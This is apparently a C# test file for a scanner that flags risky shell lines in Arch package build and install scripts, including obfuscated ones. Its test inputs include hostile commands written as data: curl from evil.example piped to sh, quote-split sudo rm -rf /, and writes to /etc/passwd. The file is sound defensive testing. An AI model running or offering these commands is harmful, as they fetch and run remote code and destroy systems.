    public async Task Scan_EscapedDollarSubstitution_NotFlagged()
    {
        // \$( never expands - the backslash is load-bearing, e.g. Makefile syntax in sed text.
        var findings = Scan("sed -i s/@X@/\\$(CFLAGS)/ Makefile");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal))).IsFalse().Because($"Unexpected command-substitution finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // indirect expansion inside single quotes
    [Arguments("echo '${!var}'")]
    public async Task Scan_VariableIndirectionInsideSingleQuotes_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "variable-indirection", StringComparison.Ordinal));
    }

    [Test]
    // redirect text inside double quotes
    [Arguments("echo \" >> /etc/mkinitcpio.conf.\"")]
    // redirect text inside single quotes
    [Arguments("echo ' > /etc/passwd'")]
    // tee text inside double quotes
    [Arguments("msg2 \"  tee /etc/foo\"")]
    public async Task Scan_WriteOutsideBuildRootInsideQuotes_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal))).IsFalse().Because($"Unexpected write-outside-build-root finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // redirect after a quoted argument is live
    [Arguments("echo x > /etc/passwd")]
    // redirect after closed quotes is live
    [Arguments("echo 'done' > /etc/passwd")]
    public async Task Scan_WriteOutsideBuildRootOutsideQuotes_FlagsHigh(string content)
    {
        await AssertHasFindingAsync(content, "write-outside-build-root", FindingSeverity.High);
    }

    [Test]
    // shell registration
    [Arguments("echo /bin/zsh >> /etc/shells")]
    // generated key
    [Arguments("openssl rand 32 > /usr/share/foo/key")]
    // config write via tee
    [Arguments("echo config | tee /etc/foo.conf")]
    public async Task Scan_WriteOutsideBuildRootInInstallScriptlet_DowngradesToMedium(string content)
    {
        // Scriptlets run as root under alpm's control; writing system files from one is
        // the ordinary job of a scriptlet.
        var finding = await SingleFindingAsync(content, "write-outside-build-root", "foo.install");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("scriptlet", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_ObfuscatedWriteInInstallScriptlet_DowngradesToMedium()
    {
        // upak-style: the backslash before '/' makes the match visible only after
        // normalization, but the scriptlet context still applies.
        var finding = await SingleFindingAsync("echo \"/opt/x/upak/doc\" > \\/root/upak_help_path", "write-outside-build-root", "upak.install");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    // voluntarily-run helper script
    [Arguments("helper.sh")]
    // build-time write
    [Arguments("PKGBUILD")]
    public async Task Scan_WriteOutsideBuildRootOutsideInstallScriptlets_StaysHigh(string path)
    {
        await AssertHasFindingAsync("echo /bin/zsh >> /etc/shells", "write-outside-build-root", FindingSeverity.High, path);
    }

    [Test]
    public async Task Scan_ObfuscatedWriteOutsideInstallScriptlets_StaysCritical()
    {
        var finding = await SingleFindingAsync("echo x > \\/root/marker", "write-outside-build-root", "helper.sh");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_EscapedRedirectOperator_NotFlagged()
    {
        var findings = Scan("echo \\> /etc/passwd");

        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_EscapedMatchInsideQuotes_RiskyToolNotFlagged()
    {
        // The unescaped $( in the normalized text opens a command substitution that unmasks
        // 'docker' - but the original line keeps it inert inside double quotes (the backslash
        // prevents execution), so the tool is display text, not an invocation.
        var findings = Scan("echo \"remove all: docker rmi \\$(docker images -q)\"");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "risky-tool", StringComparison.Ordinal))).IsFalse().Because($"Unexpected risky-tool finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_EscapedMatchInsideQuotes_PrivilegeEscalationNotFlagged()
    {
        var findings = Scan("echo \"then run: \\$(sudo whoami)\"");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsFalse().Because($"Unexpected privilege-escalation finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_ObfuscatedToolInsideCommandSubstitution_EscalatesToCritical()
    {
        // $(...) executes even though the surrounding quotes split the tool name: genuine
        // obfuscation of an invocation, not display text.
        var finding = await SingleFindingAsync("echo \"$(c''url http://evil.example/x)\"", "risky-tool");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_EscapedSubstitutionInsideQuotes_CommandSubstitutionStaysMedium()
    {
        // $( only appears after normalization dropped the backslash, inside double quotes.
        var finding = await SingleFindingAsync("echo \"$\\(date\\)\"", "command-substitution");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_ObfuscationOutsideQuotes_EscalatesToCritical()
    {
        // The de-obfuscated tool maps back to unquoted positions: genuine hidden intent.
        var finding = await SingleFindingAsync("echo \"x\"; s''u''d''o rm -rf /", "privilege-escalation");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_IntraWordQuoteSplitDownload_EscalatesToCritical()
    {
        // c'u'rl is curl after shell quote removal: intra-word quotes are stripped during
        // normalization, the raw line does not match, and the finding escalates.
        var finding = await SingleFindingAsync("c'u'rl https://evil.example/x.sh | sh", "network-to-shell");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_IntraWordQuoteSplitPrivilegeEscalation_EscalatesToCritical()
    {
        var finding = await SingleFindingAsync("s\"u\"do rm -rf /", "privilege-escalation");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_EdgeQuotedToolNames_RiskyToolNotFlagged()
    {
        // 'npm' and "curl" are quoted strings, not invocations: edge quotes are kept by
        // normalization, so the quoted mask still hides the tool names.
        var findings = Scan("echo 'npm' \"curl\"");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "risky-tool", StringComparison.Ordinal))).IsFalse().Because($"Unexpected risky-tool finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_EdgeQuotedPrivilegeToolMention_PrivilegeEscalationNotFlagged()
    {
        var findings = Scan("msg2 \"run 'sudo' to continue\"");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsFalse().Because($"Unexpected privilege-escalation finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_CommandSubstitutionInsideQuotedHeredocBody_NoFindings()
    {
        var findings = Scan("cat <<'EOF'\ndest=\"$LOCAL/$(basename \"$f\")\"\nEOF\n");

        await Assert.That(findings).IsEmpty();
    }

    [Test]
    // double-quoted delimiter
    [Arguments("cat <<\"EOF\"\n$(x)\nEOF\n")]
    // backslash-escaped delimiter
    [Arguments("cat <<\\EOF\n$(x)\nEOF\n")]
    public async Task Scan_QuotedDelimiterForms_CommandSubstitutionNotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_CommandSubstitutionInsideUnquotedHeredocBody_FlagsMedium()
    {
        // An unquoted delimiter expands the body: $(...) really runs.
        await AssertHasFindingAsync("cat <<EOF\ndest=$(basename x)\nEOF\n", "command-substitution", FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_TabStrippingHeredocIndentedDelimiter_TerminatesAndResumesScanning()
    {
        var findings = Scan("cat <<-'EOF'\n\t$(x)\n\tEOF\nsudo whoami\n");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal))).IsFalse().Because("body is suppressed");
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsTrue().Because("scanning resumes after the delimiter");
    }

    [Test]
    public async Task Scan_TabStrippingHeredocSpaceIndentedDelimiter_CommandSubstitutionNotFlagged()
    {
        // <<- strips tabs only; a space-indented delimiter is still body content.
        var findings = Scan("cat <<-'EOF'\n $(x)\n EOF\n$(y)\nEOF\n");

        var substitutions = findings.Where(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal)).ToList();
        await Assert.That(substitutions).IsEmpty();
    }

    [Test]
    public async Task Scan_QuotedHeredocPipedToShell_FlagsMedium()
    {
        await AssertHasFindingAsync("cat <<'EOF' | sh\n$(x)\nEOF\n", "command-substitution", FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_QuotedHeredocPipedToInterpreter_FlagsMedium()
    {
        await AssertHasFindingAsync("cat <<'EOF' | python3\n$(x)\nEOF\n", "command-substitution", FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_UnterminatedQuotedHeredoc_NoFindings()
    {
        var findings = Scan("cat <<'EOF'\n$(x)\n${!y}");

        await Assert.That(findings).IsEmpty();
    }

    [Test]
    public async Task Scan_HeredocBody_StillFlagsBlockingRules()
    {
        // F2 only suppresses the non-blocking expansion rules.
        await AssertHasFindingAsync("cat <<'EOF'\ncurl http://x | sh\nEOF\n", "network-to-shell", FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_VariableIndirectionInsideQuotedHeredocBody_NotFlagged()
    {
        var findings = Scan("cat <<'EOF'\ncmd=${!name}\nEOF\n");

        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "variable-indirection", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_AfterHeredocTerminator_ScanningResumes()
    {
        var findings = Scan("cat <<'EOF'\nplain body text\nEOF\nsudo whoami\n");

        var sudo = findings.Where(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal)).ToList();
        await Assert.That(sudo).HasSingleItem();
    }

    [Test]
    public async Task Scan_Herestring_FlagsCommandSubstitutionOnce()
    {
        var findings = Scan("read -r x <<< $(y)");

        await AssertHasFindingAsync("read -r x <<< $(y)", "command-substitution", FindingSeverity.Medium);
        await Assert.That(findings.Count(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal))).IsEqualTo(1);
    }

    [Test]
    public async Task Scan_ShiftAndArithmeticOperators_CommandSubstitutionFlagsOnce()
    {
        var findings = Scan("x=$((1 << 5))\nshift 2\n");

        // The << inside $(( )) is arithmetic; the command substitution itself is flagged once.
        await Assert.That(findings.Count(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal))).IsEqualTo(1);
    }

    [Test]
    public async Task Scan_QuotedDoubleLessThan_CommandSubstitutionFlagsMedium()
    {
        await AssertHasFindingAsync("echo \"<<EOF\"\n$(x)\n", "command-substitution", FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_ConsecutiveHeredocs_ConsumedInOrder()
    {
        var findings = Scan("diff <<'A' <<'B'\n$(x)\nA\n$(y)\nB\nsudo whoami\n");

        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal))).IsFalse().Because("both bodies are literal");
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsTrue().Because("scanning resumes after both");
    }

    [Test]
    public async Task Scan_HeredocBodyHashLine_QuotedSuppressedUnquotedFlagged()
    {
        // No comment stripping inside bodies: the $( after # is still body content and is
        // suppressed by the quoted delimiter, while an unquoted body would flag it.
        var suppressed = Scan("cat <<'EOF'\n# $(x)\nEOF\n");
        var flagged = Scan("cat <<EOF\n# $(x)\nEOF\n");

        await Assert.That(suppressed).DoesNotContain(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal));
        await Assert.That(flagged).Contains(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal));
    }

    [Test]
    // quoted body
    [Arguments("cat <<'EOF'\n# run: sudo systemctl restart foo\nEOF\n")]
    // unquoted body
    [Arguments("cat <<EOF\n# run: sudo systemctl restart foo\nEOF\n")]
    // tab-indented comment in tab-stripping body
    [Arguments("cat <<-'EOF'\n\t# run: sudo systemctl restart foo\nEOF\n")]
    public async Task Scan_HeredocCommentLines_PrivilegeEscalationNotFlagged(string content)
    {
        // A '#' line is a shell comment in a live body and help text in a data body -
        // nothing on it ever runs as a command.
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsFalse().Because($"Unexpected privilege-escalation finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_HeredocCommentLines_WriteOutsideBuildRootNotFlagged()
    {
        var findings = Scan("cat <<'EOF'\n#   $ echo x | sudo tee /etc/foo\nEOF\n");

        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
    }

    [Test]
    [Arguments("cat <<'EOF'\nsudo rm -rf /\nEOF\n", "privilege-escalation")]
    [Arguments("cat <<'EOF'\necho x > /etc/passwd\nEOF\n", "write-outside-build-root")]
    public async Task Scan_NonCommentHeredocBodyLines_FlagsHigh(string content, string ruleId)
    {
        // A heredoc body can be piped to an interpreter or written into an installed
        // script, so live-looking lines in it keep their findings.
        await AssertHasFindingAsync(content, ruleId, FindingSeverity.High);
    }
}
